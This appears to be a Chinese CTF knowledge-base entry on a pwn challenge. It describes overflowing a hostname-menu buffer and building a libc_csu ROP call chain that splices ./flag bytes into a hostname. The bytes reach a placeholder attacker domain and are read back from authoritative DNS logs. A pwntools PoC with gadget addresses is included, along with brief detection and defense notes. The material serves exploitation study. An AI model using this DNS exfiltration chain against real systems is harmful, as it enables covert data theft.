---
id: ctf-pwn-dns-recursive-exfil-rop-hostname-authoritative
title: PWN 盲外带 DNS 递归查询：溢出后用 libc_csu 型 call(r12,rdi,rsi,rdx) 调用链把 ./flag 字节拼进 hostname 交解析器，查询递归到攻击者权威域名从日志取回
type: scenario
domain: ctf
path: ctf/pwn
technique: dns-recursive-query-hostname-rop-libc-csu-exfil
tags:
- pwn
- dns-exfil
- recursive-query
- rop
- libc-csu
- hostname
- blind-exfil
- stack-overflow
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1396
  verified_at: '2026-12-19T22:47:31+08:00'
  notes: 已对照原文 PoC 核对 libc_csu call 链与 DNS 递归外带；原文未逐函数命名，按参数推断 confidence=medium
url: /docs/ctf/pwn/ctf-pwn-dns-recursive-exfil-rop-hostname-authoritative/
draft: false
kb_aliases:
- DNS 递归查询外带
- 权威服务器 exfil
- hostname 拼接外带 flag
- libc_csu 调用链外带
- 无回显 pwn DNS 外带
---

## 一句话结论

程序没有输出 flag 的路径时，可利用"解析主机名"功能做盲外带：先 add 三个条目（占位 hostname、攻击者控制的 `<sub>.<authoritative-domain>`、`./flag`），用 edit 溢出索引 0 的缓冲区改返回地址，接 libc_csu 型通用调用 gadget `call(r12, rdi, rsi, rdx)` 依次调用三个库函数，把 `./flag` 中第 index 个字节拼进 hostname 串并调用解析入口；解析触发对攻击者权威域名子域的递归查询，从权威 DNS 日志逐字节读出 flag。原文 `call()` 用 `p64(0x4012AA)...p64(0x401290)` 布置 r12/rdi/rsi/rdx 并 `call r12`。

## 原理

- **触发点**：菜单 `do(index)` 会对存储的 hostname 调解析函数；`add(length, hostname)` 存入 hostname；`edit(index, data)` 可改条目内容。
- **溢出与控制流**：原文 PoC 的 `add(p, 100, './flag')` 与 `add(p, 100, 'a.<attacker>')` 之后，先 `do(p, 0)` 拿到 `Unknown host!` 确认索引 0 会走解析路径，随后 `edit(p, 0, '\x00'*0x1A0 + p64(0) + call(...) + call(...) + call(...))` 溢出索引 0 的缓冲区覆盖控制流位置；edit 返回时即执行该调用链并触发解析。
- **libc_csu 型 call gadget**：原文辅助函数
  `p64(0x4012AA) + p64(0) + p64(1) + p64(r12) + p64(rdx) + p64(rsi) + p64(rdi) + p64(0x401290) + p64(0)*7`
  是典型的 `__libc_csu_init` 调用原语：通过 pop 链设置 `r12=目标函数`、`rdi/rsi/rdx=参数`，最后 `call r12`。
- **三个调用（原文参数）**：`call(0x601FE8, 0x602368, 0, 0)`；`call(0x601FB8, 0, 0x6021e4 - index, index + 1)`；`call(0x601FD0, 0x6021e4 - index, 0, 0)`。按参数与行为推断：`0x601FB8`/`0x601FD0` 类位于拼接/拷贝 `./flag` 的第 index 字节到 hostname 缓冲区 `0x602368`，`0x601FE8` 为解析入口（原文未逐一给函数名，按调用参数与效果推断，confidence 记 medium）。
- **为什么外带成立**：主机名解析会走 DNS 递归查询，受害机 resolver 会为 `<flagbyte>.<sub>.<authoritative-domain>` 向上查询，攻击者在权威域名服务器日志里看到新增子域即可还原该字节；index 从 0 到 `flag_len-1` 重复连接逐字节取。
- **边界**：需要程序进程能出公网 DNS 且攻击者拥有可控权威独占域名（原文借用了他人提供的 DNS log 域名）；解析入口确实发起查询才成立。

## 触发条件

- pwn 题带 hostname 解析菜单（add/do/edit），且存在可溢出控制返回地址的编辑点；
- 程序能向外部递归解析 DNS；
- 攻击者有可控权威域名并能读查询日志（如 DNS log 平台）。

## 利用步骤

1. 逆程序找 add/do/edit 与解析 hostname 的调用，确认溢出长度与可控位置。
2. 准备权威域名/DNS log 子域；add 条目：索引 0 占位 hostname、索引 1 `a.<attacker>.<domain>`、索引 2 `./flag`。
3. `edit` 索引 0 溢出，布置 libc_csu call 链：把 `./flag` 的 index 字节拼进 hostname 串（`0x602368`）并调解析入口；edit 返回即执行。
4. 从权威 DNS 日志看新子域取字节（edit 返回前可先 `do(0)` 收 `Unknown host!` 确认解析路径）；index=0..flag_len-1 循环拼接。

## PoC

```python
from pwn import *
def call(r12, rdi, rsi, rdx):
    # libc_csu 风格：设置 r12=目标函数、rdi/rsi/rdx=参数，最后 call r12
    s  = p64(0x4012AA) + p64(0) + p64(1) + p64(r12) + p64(rdx) + p64(rsi) + p64(rdi)
    s += p64(0x401290) + p64(0) * 7
    return s

# add(p, 100, 'a'*16); add(p, 100, 'a.<attacker>.<domain>'); add(p, 100, './flag')
# do(p, 0); recvuntil('Unknown host!')    # 确认解析路径
# edit(p, 0, b'\x00'*0x1A0 + p64(0)       # 溢出返回时执行调用链
#      + call(0x601FE8, 0x602368, 0, 0)
#      + call(0x601FB8, 0, 0x6021e4 - index, index + 1)
#      + call(0x601FD0, 0x6021e4 - index, 0, 0))
# 之后在权威 DNS 日志读取 index 对应字节，index 从 0 循环到 flag 结束
```

## 变体与关联

- 其它无回显外带：DNS 隧道取证 [[ctf-forensics-soc-dns-tunnel-base32-pat-exfil]]、命令注入层 DNS 外带 [[ctf-web-noecho-ping-base64-dns-exfil]]、ICMP 隧道外带 [[ctf-forensics-icmp-tunnel-strip-header-inner-ethernet-pcap]]。
- 变体：把 flag 编码成多标签子域（base32/hex 一次多字节）；无公网 DNS 时改 HTTP/ICMP/时序盲注；gadget 换成 `setcontext`/onegadget 直接调 `system("curl ...")`。

## 检测与防御

- 检测：监控高频、随机长子域查询与非常规域名的 DNS 请求；出站 DNS 只允许内部 resolver 且用日志/密罐域捕获。
- 防御：限制被测程序出网（容器网络隔离），DNS 只走受控 resolver。
